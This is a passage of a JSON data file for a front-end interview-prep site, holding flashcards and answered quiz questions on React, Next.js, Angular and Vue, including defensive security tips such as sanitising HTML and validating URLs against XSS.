plugin","eslint-plugin-jsx-a11y"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-security","h":"Security in React apps","cards":[["React auto-escapes…","Text and attribute values."],["Sanitise HTML with","DOMPurify"],["Dangerous URL scheme","javascript:"],["Client bundle secrets","Are public. Keep secrets server-side."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-machine","h":"Machine coding round: approach and practice","cards":[["Machine coding priority","Working core flow first."],["Nested data state options","Nested tree or normalised map."],["Star rating ARIA","radiogroup + radio + aria-checked"],["Always clean up","Timers, listeners, requests."]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-class","h":"Class components and lifecycle methods","cards":[["Class version of React.memo","<code>PureComponent</code>"],["Hook equivalent of an instance field","<code>useRef</code>"],["componentDidMount runs…","Before paint, unlike <code>useEffect</code>"],["Still needs a class","Error boundaries"]],"viz":"classlife","iq":[0,0,0,0,0,0]},{"k":"","id":"re-query","h":"TanStack Query in depth","cards":[["Default staleTime","0, so data is stale immediately"],["First step of an optimistic update","<code>cancelQueries</code>"],["Keep the old page while loading the next","<code>placeholderData: keepPreviousData</code>"],["No data yet vs any request running","<code>isPending</code> vs <code>isFetching</code>"]],"viz":"queryflow","iq":[0,0,0,0,0,0,0]},{"k":"","id":"re-redux","h":"Redux Toolkit in depth","cards":[["Thunk","A function you dispatch, called with <code>dispatch</code> and <code>getState</code>"],["Library behind \"mutations\" in createSlice","Immer"],["Signature of a middleware","<code>store =&gt; next =&gt; action =&gt; …</code>"],["Avoid re-renders from derived arrays","<code>createSelector</code>"]],"viz":"reduxflow","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-router","h":"Routing with React Router","cards":[["Where nested routes render","<code>&lt;Outlet /&gt;</code>"],["Active menu links","<code>NavLink</code>"],["Redirect from a loader","<code>throw redirect('/login')</code>"],["Remix today","React Router's framework mode"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-suspense","h":"Suspense and code splitting in depth","cards":[["Keep old UI while new content loads","<code>startTransition</code>"],["Force a new fallback","Change the <code>key</code>"],["Hide the delay of a lazy chunk","Start the import on hover or focus"],["Loading vs failure","Suspense vs error boundary"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-new","h":"What's new: React 19.2 and 19.3","cards":[["Keep the state of a hidden tab","<code>&lt;Activity mode=\"hidden\"&gt;</code>"],["Label the reason for a transition","<code>addTransitionType('next')</code>"],["Client-only rendering in 19.3","<code>use(browser())</code> inside Suspense"],["Ref to a group without a wrapper","A Fragment ref"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-output","h":"Predict the output: React snippets","cards":[["Effects order","Child before parent"],["Updates after await (React 18+)","Batched into one render"],["Reset state in the same position","Give it a different <code>key</code>"],["0 &amp;&amp; &lt;List /&gt; renders","The number 0"]],"react":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-solved","h":"Solved machine coding: search, infinite scroll and modal","cards":[["Two parts of a correct live search","Debounce and cancel the old request"],["Trigger for infinite loading","<code>IntersectionObserver</code> on a sentinel element"],["Native modal API","<code>dialog.showModal()</code>"],["Where to put modal padding","On an inner element, so backdrop clicks can be detected"]],"react":1,"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"A parent re-renders. Its child receives the same props and is not memoized. Does the child re-render?","o":["No, props are the same","Yes, children re-render when their parent does","Only if it uses context","Only in Strict Mode"],"a":1,"e":"Without React.memo, a parent render always re-renders its children. Props equality isn’t checked."},{"q":"React.memo(Child) is used, but the parent passes onClick={() => save()}. Result?","o":["Child skips re-render","Child still re-renders because the function is new each time","React throws","The function is cached automatically without the compiler"],"a":1,"e":"A new function reference fails the Object.is check. Wrap it in useCallback, or use the React Compiler."},{"q":"You use array index as key and delete the first item of a list of inputs. What happens to typed text?","o":["It stays with the right item","It shifts to the wrong items","All inputs clear","React throws a key error"],"a":1,"e":"State follows the key. With index keys, every item after the deletion now has the previous item’s key."},{"q":"Which runs before the browser paints?","o":["useEffect","useLayoutEffect","both","neither"],"a":1,"e":"useLayoutEffect runs synchronously after DOM mutation and before paint. useEffect runs after paint."},{"q":"setCount(count + 1) is called three times in one click handler. With count = 0, the next render shows…","o":["3","1","0","2"],"a":1,"e":"All three calls read the same count from the closure. Use setCount(c => c + 1) to get 3."},{"q":"What does \"use client\" at the top of a file do?","o":["Makes only that component render on the client, without SSR","Marks a client boundary: that module and its imports ship to the browser, and are still SSR-rendered","Disables Server Components app-wide","Enables hooks in Server Components"],"a":1,"e":"Client Components are still server-rendered to HTML. The directive decides which code ships as JS and hydrates."},{"q":"Why should you never define a component inside another component's body?","o":["It's a syntax error","It gets a new identity each render, so React remounts it and its state is lost","Hooks stop working","It can't receive props"],"a":1,"e":"A different function reference means a different element type to the reconciler."},{"q":"user.name = \"x\"; setUser(user); What happens?","o":["Re-render with the new name","No re-render, because it's the same object reference","Error thrown","Double render"],"a":1,"e":"Object.is(prev, next) is true. Create a new object instead."},{"q":"An error thrown inside an onClick handler is caught by an error boundary?","o":["Yes","No, boundaries only catch errors during rendering and lifecycles","Only in production","Only with Suspense"],"a":1,"e":"Use try/catch in handlers, or useErrorBoundary from react-error-boundary."},{"q":"Which RTL query should you prefer?","o":["getByTestId","getByRole","container.querySelector","getByClassName"],"a":1,"e":"Role queries mirror how assistive tech and users find elements."},{"q":"Which hook subscribes safely to an external store like Redux or matchMedia?","o":["useEffect + useState","useSyncExternalStore","useMemo","useLayoutEffect"],"a":1,"e":"It prevents tearing in concurrent rendering and supports server snapshots."},{"q":"In the App Router, which file keeps its state across navigations between sibling pages?","o":["template.tsx","layout.tsx","page.tsx","loading.tsx"],"a":1,"e":"Layouts persist; templates remount."},{"q":"Best TypeScript pattern for async UI state?","o":["Separate booleans isLoading, isError, data?","A discriminated union on status","any","An enum of strings plus optional fields"],"a":1,"e":"Each status carries exactly the fields that exist in it, so impossible combinations can't be written."},{"q":"roomId changes. Which runs first?","o":["The new effect","The previous effect’s cleanup","Both together","Neither"],"a":1,"e":"React cleans up the old synchronisation first."},{"q":"Does React.memo prevent re-renders caused by a context change the component reads?","o":["Yes","No"],"a":1,"e":"Context updates bypass memo."},{"q":"In React 19, how does a function component receive a ref?","o":["Only via forwardRef","As a regular ref prop","Via useRef only","It can’t"],"a":1,"e":"ref is now a normal prop."},{"q":"Which update can be interrupted mid-render?","o":["A click handler update","A startTransition update","A flushSync update","A layout effect"],"a":1,"e":"Transitions are low priority and interruptible."},{"q":"Two components call the same custom hook. Their state is…","o":["Shared","Independent","Shared only in Strict Mode","Global"],"a":1,"e":"Hooks share logic, not state."},{"q":"Which is still an XSS risk in React?","o":["{user.name}","<a href={user.url}> without validation","className={user.theme}","key={user.id}"],"a":1,"e":"javascript: URLs execute on click."},{"q":"Which tree does React build during render?","o":["Current","Work-in-progress","Shadow","Static"],"a":1,"e":"It swaps to current on commit."}]},{"id":"nextjs","n":10,"title":"Next.js","meta":"Routing, RSC, Cache Components, actions, security","lead":"The React framework most teams ship, up to date with Next.js 16: routing and layouts, rendering, Server and Client Components, caching with Cache Components, Server Actions, errors, security, testing and upgrades, with a worked build and a case study.","secs":[{"k":"","id":"nx-intro","h":"What Next.js adds to React","cards":[["What does Next.js add to React?","Routing, server rendering, data fetching and caching, a server layer, optimisations."],["App Router default component type","Server Components"],["Pages Router data functions","getServerSideProps, getStaticProps, getStaticPaths"],["When might a Vite SPA be better?","Auth-only, highly interactive apps with no SEO needs."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-routing","h":"Routing, layouts and navigation","cards":[["layout vs template","Layout persists across navigation; template remounts."],["Route group syntax","(folder): organises routes without changing the URL."],["Intercepting route syntax","(.)segment: show a route inside the current layout, as a modal."],["Navigation hooks package","next/navigation"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-rendering","h":"Rendering strategies: static, dynamic, ISR, streaming, PPR","viz":"renderrace","cards":[["SSG vs ISR","SSG: built once. ISR: rebuilt in the background after revalidate or on demand."],["What triggers dynamic rendering?","cookies(), headers(), searchParams, connection(), uncached data."],["Purpose of generateStaticParams","Prebuild dynamic routes at build time."],["What is selective hydration?","Each Suspense boundary hydrates independently as soon as it’s ready."]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-rsc","h":"Server and Client Components in practice","cards":[["RSC vs SSR","RSC: server-only components, no JS shipped. SSR: HTML for first load, code still hydrates."],["Where should \"use client\" go?","On the smallest interactive leaf components."],["How to guard server modules","import \"server-only\""],["Client-visible env var prefix","NEXT_PUBLIC_"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-data","h":"Data fetching patterns","cards":[["Request memoisation","Identical fetches in one render run once."],["Fix sequential awaits","Promise.all, or start promises early and await later."],["Pass data lazily to a client","Pass a promise; read it with use() inside Suspense."],["When to fetch on the client","Interaction-driven, real-time or polling data."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-cache","h":"Caching and revalidation","cards":[["Four Next.js caches","Request memoisation, Data Cache, Full Route Cache, Router Cache."],["Opt a fetch into caching","cache: \"force-cache\" or next: { revalidate, tags }"],["Directive to cache a function","\"use cache\" (with cacheLife and cacheTag)"],["Client-side refresh","router.refresh()"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-actions","h":"Server Actions and mutations","cards":[["What does \"use server\" do?","Marks functions callable from the client as Server Actions."],["Three hooks around actions","useActionState, useFormStatus, useOptimistic"],["Security checklist for actions","Authenticate, authorise, validate, revalidate."],["When to use a route handler instead","Public APIs, webhooks, GET endpoints, streaming."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-handlers","h":"Route handlers and proxy (formerly middleware)","cards":[["Route handler file","route.ts exporting GET, POST, etc."],["Middleware is renamed to…","proxy.ts in Next 16"],["Limit middleware scope with","config.matcher"],["Webhook rule","Verify the signature before trusting the payload."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-auth","h":"Authentication and authorisation","cards":[["Session cookie flags","httpOnly, Secure, SameSite"],["What is a DAL?","A server-only data access layer that checks auth for every read and write."],["Why not auth in layouts only?","Layouts don’t re-run per child navigation; actions bypass them."],["JWT vs DB sessions trade-off","JWT: no lookup, hard to revoke. DB: revocable, needs a lookup."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-perf","h":"Optimisation, metadata and SEO","cards":[["next/image for LCP","preload (or loading=\"eager\" with fetchPriority=\"high\") on the hero image only."],["Per-page dynamic metadata","export async function generateMetadata()"],["next/font CLS fix","Metric-matched fallback fonts with size-adjust."],["Bundle analysis tool","@next/bundle-analyzer"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-deploy","h":"Deployment, runtimes and configuration","cards":[["Slim Docker output","output: \"standalone\""],["Static-only output","output: \"export\""],["Where observability is set up","instrumentation.ts"],["Self-hosted ISR across instances","Configure a shared cache handler, such as Redis."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-pages","h":"Pages Router essentials","cards":[["ISR in the Pages Router","Return revalidate: N from getStaticProps."],["_app vs _document","_app: wraps pages on client and server. _document: server-only HTML shell."],["fallback: true requires","A fallback UI using router.isFallback"],["Where Pages Router props end up","Serialised in __NEXT_DATA__ in the HTML."]],"iq":[0,0,0,0,0]},{"k":"","id":"nx-cc","h":"Cache Components and 'use cache'","cards":[["Turn it on","<code>cacheComponents: true</code>"],["Set how long an entry lives","<code>cacheLife('hours')</code>"],["Make personal data safe to cache","Read it outside and pass it as an argument"],["Guarantee a page stays static","<code>export const ensureStatic = 'navigation'</code>"]],"viz":"cachecomp","iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-navigation","h":"How navigation, prefetching and the RSC payload work","cards":[["Show pending state inside a Link","<code>useLinkStatus</code>"],["New server data, same client state","<code>router.refresh()</code>"],["Change the URL without asking the server","<code>window.history.replaceState</code>"],["Biggest cause of a large RSC payload","Too much data in Client Component props"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-errors","h":"Error handling in the App Router","cards":[["Validation errors in an action","Return them, don't throw"],["Error in the root layout","<code>global-error.tsx</code>"],["Find the real error in production","Match the <code>digest</code> in the server logs"],["Report all server errors","<code>onRequestError</code> in <code>instrumentation.ts</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-security","h":"Security in Next.js apps","cards":[["Make a module server-only","<code>import 'server-only'</code>"],["Server Action behind a proxy domain","<code>serverActions.allowedOrigins</code>"],["Cost of a CSP nonce","Pages must render per request"],["Three checks in every action","Session, permission, input"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-upgrade","h":"Next.js versions: what changed from 13 to 16","cards":[["First version with async params","15, and required in 16"],["Single-argument revalidateTag in 16","Deprecated: pass a profile such as <code>'max'</code>"],["Default bundler since 16","Turbopack"],["Run the official codemods","<code>npx @next/codemod@latest upgrade</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-testing","h":"Testing and debugging Next.js apps","cards":[["Log server fetches and cache hits","<code>logging.fetches</code> in <code>next.config</code>"],["Mock redirect correctly","Make it throw, like the real one"],["High time to first byte","Something is awaited before the first Suspense boundary"],["Run end-to-end tests against","<code>next build &amp;&amp; next start</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-build","h":"Build it: a product list with search, filters and pagination","cards":[["Source of truth for filters","The URL"],["Update the URL while typing","Debounced <code>router.replace</code>"],["Pagination controls should be","Links"],["Price in a cart action comes from","The database, never the form"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-case","h":"Case study: choosing rendering for an online shop","cards":[["Refresh one product everywhere","A tag per product, such as <code>product-42</code>"],["Price at checkout","Read again on the server"],["Optional content that may fail","Its own Suspense and error boundary"],["Unknown product","<code>notFound()</code>, which adds <code>noindex</code> if the shell was already sent"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"In the App Router, what makes a route dynamic?","o":["Using Link","Reading cookies() or headers()","Using next/image","Having a layout"],"a":1,"e":"Request-time APIs opt the route into per-request rendering."},{"q":"From Next 15, fetch in a Server Component is…","o":["Cached forever","Uncached unless you opt in","Cached for 60s","Only cached in production"],"a":1,"e":"Opt in with cache: \"force-cache\", revalidate or \"use cache\"."},{"q":"A Client Component needs to show server-rendered content. How?","o":["Import the Server Component","Receive it as children from a Server Component","Fetch HTML in useEffect","Use getServerSideProps"],"a":1,"e":"Composition via props crosses the boundary."},{"q":"Which is true about Server Actions?","o":["They’re private functions","They’re POST endpoints that must check auth themselves","They only work with JavaScript enabled","They’re for fetching data"],"a":1,"e":"Every action is publicly callable; authenticate and authorise inside."},{"q":"layout.tsx vs template.tsx: which remounts on navigation?","o":["layout","template","both","neither"],"a":1,"e":"Templates create a new instance per navigation."},{"q":"ISR with revalidate 60: the first request after expiry gets…","o":["A fresh render","The stale page while regeneration runs in the background","An error","A 304"],"a":1,"e":"Stale-while-revalidate semantics."},{"q":"Where should \"can this user delete this invoice?\" be enforced?","o":["The proxy only","The data access layer or the action that deletes","The UI","next.config"],"a":1,"e":"Authorisation belongs next to the data operation."},{"q":"Which runtime supports all npm packages and Node APIs?","o":["Edge","Node.js","Browser","Both equally"],"a":1,"e":"Edge supported a Web API subset only, and is now deprecated."},{"q":"next/image with fill and no sizes will likely…","o":["Download too-large images","Fail to render","Load AVIF only","Disable lazy loading"],"a":0,"e":"Without sizes, the browser assumes 100vw."},{"q":"getStaticPaths fallback: false returns what for an unlisted path?","o":["SSR","A fallback UI","404","The home page"],"a":2,"e":"Only prebuilt paths exist."}]},{"n":11,"secs":[{"k":"","id":"ng-basics","h":"Components, templates and data binding","cards":[["[(x)] is short for…","<code>[x]</code> plus <code>(xChange)</code>"],["Required part of @for","<code>track</code>, with a stable id"],["Default since Angular 19","Standalone components"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-comm","h":"Inputs, outputs and content projection","cards":[["Required signal input","<code>input.required&lt;string&gt;()</code>"],["Two-way binding on your own component","<code>model()</code>"],["Query for projected content","<code>contentChild()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-directives","h":"Directives and pipes","cards":[["A component is a directive with…","A template"],["Pure pipe re-runs when…","An argument's value or reference changes"],["Modern replacement for @HostListener","The <code>host</code> object"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-lifecycle","h":"Lifecycle hooks","cards":[["First hook where inputs are available","<code>ngOnChanges</code>, then <code>ngOnInit</code>"],["Cleanup outside ngOnDestroy","<code>inject(DestroyRef).onDestroy(fn)</code>"],["Browser-only render hook","<code>afterNextRender</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-signals","h":"Signals, computed and effect","cards":[["Cached, lazy, read-only derived value","<code>computed</code>"],["Read without tracking","<code>untracked(() =&gt; x())</code>"],["How signals compare values","<code>Object.is</code>, so new references matter"]],"viz":"ngsignals","iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"ng-cd","h":"Change detection: OnPush and zoneless","cards":[["Default strategy since Angular 22","OnPush. The old behaviour is called <code>Eager</code>"],["What zone.js does","Patches async APIs so Angular knows something may have changed"],["Cause of ExpressionChanged…","State changed while Angular was checking"]],"viz":"ngcd","iq":[0,0,0,0,0,0,0]},{"k":"","id":"ng-di","h":"Dependency injection","cards":[["First place Angular looks for a provider","The component's own element injector"],["Token for a non-class value","<code>new InjectionToken&lt;T&gt;('name')</code>"],["NG0203 means…","<code>inject()</code> was called outside an injection context"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"ng-rxjs","h":"RxJS that interviews ask about","cards":[["Cancels the previous inner stream","<code>switchMap</code>"],["Emits once when all complete","<code>forkJoin</code>"],["Ends a stream with the component","<code>takeUntilDestroyed()</code>"]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"ng-http","h":"HTTP, interceptors and resources","cards":[["Change a request in an interceptor","<code>req.clone({ … })</code>"],["Reactive GET as signals","<code>httpResource(() =&gt; url)</code>"],["Why you may need withXhr()","Upload progress events"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-routing","h":"Routing, guards and lazy loading","cards":[["Params as component inputs","<code>withComponentInputBinding()</code>"],["Redirect from a guard","Return a <code>UrlTree</code>"],["Guard that runs before lazy code loads","<code>canMatch</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-forms","h":"Template-driven, reactive and signal forms","cards":[["Valid result from a validator","<code>null</code>"],["Bridge for a custom reactive input","<code>ControlValueAccessor</code>"],["Source of truth in Signal Forms","Your own model signal"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"ng-state","h":"State management: services, NgRx and SignalStore","cards":[["NgRx flow","Action, reducer, store, selector, with effects for async work"],["Expose a signal safely","<code>asReadonly()</code>"],["SignalStore update function","<code>patchState(store, …)</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-perf","h":"Performance: defer, SSR and hydration","cards":[["Default @defer trigger","<code>on idle</code>"],["Avoids a layout shift with @defer","A placeholder with the final size"],["Keep a block static until needed","<code>@defer (hydrate on …)</code>"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"ng-testing","h":"Testing Angular components and services","cards":[["Default test runner since Angular 21","Vitest"],["Run a guard in a test","<code>TestBed.runInInjectionContext()</code>"],["Wait for rendering","<code>await fixture.whenStable()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-upgrade","h":"NgModules, upgrades and comparisons","cards":[["Upgrade command","<code>ng update @angular/core@N @angular/cli@N</code>"],["AOT stands for…","Ahead-of-time: templates are compiled during the build"],["Why module-based apps were harder to split","A component's dependencies were hidden in its module"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-cli","h":"The CLI, project structure and builds","cards":[["Where app-wide providers go","<code>app.config.ts</code>"],["Run code before the first render","<code>provideAppInitializer()</code>"],["Size limits for a build","Budgets in <code>angular.json</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-templates","h":"ng-template, ng-container and dynamic components","cards":[["Default template variable","<code>$implicit</code>, read with <code>let-x</code>"],["Group without a DOM element","<code>&lt;ng-container&gt;</code>"],["Render a component class from data","<code>NgComponentOutlet</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-styling","h":"Styles, encapsulation and animations","cards":[["Default encapsulation","Emulated, with generated attributes"],["Keep an element until its exit animation ends","<code>animate.leave</code>"],["Crosses encapsulation safely","CSS variables"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-interop","h":"Signals and RxJS together","cards":[["toSignal for a BehaviorSubject without undefined","<code>requireSync: true</code>"],["Observable-based resource","<code>rxResource({ params, stream })</code>"],["Cancel a fetch in a resource loader","Pass the <code>abortSignal</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-dynforms","h":"Dynamic forms and custom controls","cards":[["Provider for a custom control","<code>NG_VALUE_ACCESSOR</code> with <code>multi: true</code>"],["Add a row to a form array","<code>lines.push(newLine())</code>"],["Condition in Signal Forms","<code>applyWhen</code> or <code>hidden</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-security","h":"Security in Angular apps","cards":[["Cookie and header for CSRF","<code>XSRF-TOKEN</code> and <code>X-XSRF-TOKEN</code>"],["What [innerHTML] removes","Scripts, event handlers and unsafe elements"],["CSP support attribute","<code>ngCspNonce</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-arch","h":"Structuring a large Angular app","cards":[["Direction of dependencies","Feature to data to shared, never back"],["Enforces library boundaries in a monorepo","Nx"],["Where feature-only services are provided","In the feature's route <code>providers</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-cdk","h":"Accessible UI with the CDK and Angular Aria","cards":[["Tell a screen reader about a change","<code>LiveAnnouncer</code>"],["Keep focus inside an element","<code>cdkTrapFocus</code>"],["Accessible patterns without styles","<code>@angular/aria</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ng-output","h":"Predict the output: Angular and RxJS","cards":[["Order of view hooks","Child first, then parent"],["First value a late BehaviorSubject subscriber gets","The current one"],["combineLatest starts when…","Every source has emitted once"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ng-machine","h":"Machine coding: a searchable table","cards":[["Order of the pipeline","Filter, sort, page"],["Reset page when the list changes","<code>linkedSignal</code> with the list as its source"],["Sort without changing the original","<code>toSorted()</code>"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which change updates the view in a zoneless Angular app?","o":["A plain field set in setTimeout","A signal read by the template being set","Any resolved promise","Mutating an array in place"],"a":1,"e":"The signal write is what notifies Angular."},{"q":"A search box sends a request for each keystroke, and old responses must not win. Use…","o":["mergeMap","concatMap","switchMap","exhaustMap"],"a":2,"e":"switchMap cancels the previous request."},{"q":"Which strategy does a new component use in Angular 22 if you don't set one?","o":["Eager","OnPush","Default","Manual"],"a":1,"e":"OnPush became the default in version 22."},{"q":"A total depends on price and quantity signals. The best tool is…","o":["effect","computed","linkedSignal","ngDoCheck"],"a":1,"e":"It's derived, cached and never out of date."},{"q":"You list a root service in a component's providers as well. What happens?","o":["A compile error","Nothing changes","That component gets its own instance","The root instance is replaced"],"a":2,"e":"The closest provider wins."},{"q":"Which guard stops the code of a lazy route from being downloaded?","o":["canActivate","canMatch","canDeactivate","resolve"],"a":1,"e":"It runs before the route is matched and loaded."},{"q":"A reactive forms validator should return what when the value is valid?","o":["true","{}","undefined only","null"],"a":3,"e":"Any object means there's an error."},{"q":"Where should catchError go in a search stream?","o":["After switchMap","On the request inside switchMap","Before debounceTime","In the template"],"a":1,"e":"Outside, one failure ends the whole stream."},{"q":"What must every @for block have?","o":["@empty","$index","track","An async pipe"],"a":2,"e":"track gives each item an identity."},{"q":"Which code is safest for a chart library in an app with SSR?","o":["The constructor","ngOnInit","afterNextRender","A resolver"],"a":2,"e":"It runs only in the browser, after rendering."},{"q":"inject() throws NG0203. The most likely reason?","o":["The service has no methods","It was called in an event handler","OnPush is on","Two modules import it"],"a":1,"e":"inject() needs an injection context."},{"q":"What does hydration do?","o":["Compresses HTML","Draws the page again in the browser","Reuses the server's DOM and adds listeners","Caches API calls on disk"],"a":2,"e":"Without it the HTML would be thrown away and rebuilt."},{"q":"A component must render a template many times, each with different data. Use…","o":["ng-content","ng-template with ngTemplateOutlet","ng-container","innerHTML"],"a":1,"e":"Projected content is rendered once."},{"q":"A parent's CSS doesn't reach inside a child component. Why?","o":["The CSS loaded late","OnPush blocks it","Emulated view encapsulation","The child has no selector"],"a":2,"e":"Styles apply to the component's own template."},{"q":"[innerHTML] is bound to text that contains a script tag. Angular…","o":["runs it","removes it","throws","shows it as text"],"a":1,"e":"The value is sanitised."},{"q":"Which identity should rows of a FormArray be tracked by?","o":["$index","The control itself","The value","Nothing"],"a":1,"e":"Index mixes up rows after a removal."},{"q":"A signal is set three times in a row. A subscriber to toObservable(signal) receives…","o":["three values","the last value","nothing","the first value"],"a":1,"e":"It emits through an effect that runs afterwards."},{"q":"console.log('A'); of(1).subscribe(log); console.log('B') prints…","o":["A, B, 1","A, 1, B","1, A, B","A, B"],"a":1,"e":"of sends its value during subscribe."}],"id":"angular","title":"Angular","meta":"Signals, change detection, DI, RxJS, forms","lead":"Angular as teams use it today, with the older code you’ll still meet at work: signals, OnPush and zoneless change detection, dependency injection, RxJS, routing, all three kinds of forms, SSR, security, upgrades, output questions and machine coding."},{"n":12,"secs":[{"k":"","id":"vu-basics","h":"Templates, directives and single-file components","cards":[["Short form of v-bind and v-on","<code>:</code> and <code>@</code>"],["In Vue 3, v-if and v-for on one element","<code>v-if</code> runs first"],["Style a child from scoped CSS","<code>:deep()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-reactivity","h":"Reactivity: ref, reactive and proxies","cards":[["What reading and writing do","Read tracks, write triggers"],["Keep reactivity when destructuring","<code>toRefs(state)</code>"],["Reactive only at the top level","<code>shallowRef</code>"]],"viz":"vureact","vue":1,"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"vu-computed","h":"computed, watch and watchEffect","cards":[["Runs immediately and tracks automatically","<code>watchEffect</code>"],["Watch a single prop","<code>watch(() =&gt; props.id, fn)</code>"],["Cancel old work in a watcher","<code>onWatcherCleanup</code> (3.5+)"]],"vue":1,"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"vu-comm","h":"Props, emits, v-model and provide/inject","cards":[["Macro for v-model support","<code>defineModel()</code>"],["Where undeclared attributes go","The component's root element"],["Typed key for provide/inject","<code>InjectionKey&lt;T&gt;</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-slots","h":"Slots, Teleport and KeepAlive","cards":[["Pass data from child to slot content","<code>&lt;slot :item=\"item\" /&gt;</code>"],["Hook when a kept-alive component returns","<code>onActivated</code>"],["Render a dialog under body","<code>&lt;Teleport to=\"body\"&gt;</code>"]],"vue":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"vu-lifecycle","h":"Lifecycle hooks and template refs","cards":[["Template ref helper in 3.5","<code>useTemplateRef('name')</code>"],["Expose a method from script setup","<code>defineExpose({ focus })</code>"],["Hook for DOM measurements","<code>onMounted</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-composables","h":"Composables and the Composition API","cards":[["Read a value, ref or getter","<code>toValue()</code>"],["Cleanup in a composable","<code>onWatcherCleanup</code> or <code>onScopeDispose</code>"],["What replaced mixins","Composables"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-router","h":"Vue Router","cards":[["Param as a component prop","<code>props: true</code>"],["Current route vs router","<code>useRoute()</code> vs <code>useRouter()</code>"],["Guard for unsaved changes","<code>onBeforeRouteLeave</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-pinia","h":"State management with Pinia","cards":[["Keep store state reactive when destructuring","<code>storeToRefs(store)</code>"],["Getter in a setup store","A <code>computed</code>"],["Vuex concept missing in Pinia","Mutations"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-perf","h":"Rendering and performance","cards":[["Compiler hints on dynamic elements","Patch flags"],["Skip updates until listed values change","<code>v-memo</code>"],["Vapor Mode removes…","The virtual DOM, for components that opt in"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-nuxt","h":"SSR and Nuxt","cards":[["State per request in Nuxt","<code>useState('key', () =&gt; value)</code>"],["Ids that match on server and client","<code>useId()</code>"],["Cache and refresh in the background","<code>routeRules</code> with <code>swr</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-testing","h":"TypeScript and testing","cards":[["Check types in templates","<code>vue-tsc --noEmit</code>"],["Events a component sent","<code>wrapper.emitted('name')</code>"],["Wait for resolved requests in tests","<code>await flushPromises()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-options","h":"Options API, Vue 2 and migration","cards":[["Vue 2 end of life","31 December 2023"],["Migration build package","<code>@vue/compat</code>"],["Replacement for .sync","<code>v-model:propName</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-forms","h":"Forms, validation and accessibility","cards":[["Update on change instead of input","<code>v-model.lazy</code>"],["Unique id, safe with SSR","<code>useId()</code>"],["Connects an error to its input","<code>aria-describedby</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-directives","h":"Custom directives and plugins","cards":[["Short function form of a directive runs in…","<code>mounted</code> and <code>updated</code>"],["Register a plugin","<code>app.use(plugin, options)</code>"],["Directive attributes during SSR","<code>getSSRProps</code>"]],"vue":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"vu-async","h":"Async components, Suspense and errors","cards":[["Stop an error from going further up","Return <code>false</code> from <code>onErrorCaptured</code>"],["App-wide error hook","<code>app.config.errorHandler</code>"],["Vite event for a failed chunk","<code>vite:preloadError</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-transition","h":"Transitions and animations","cards":[["Old element 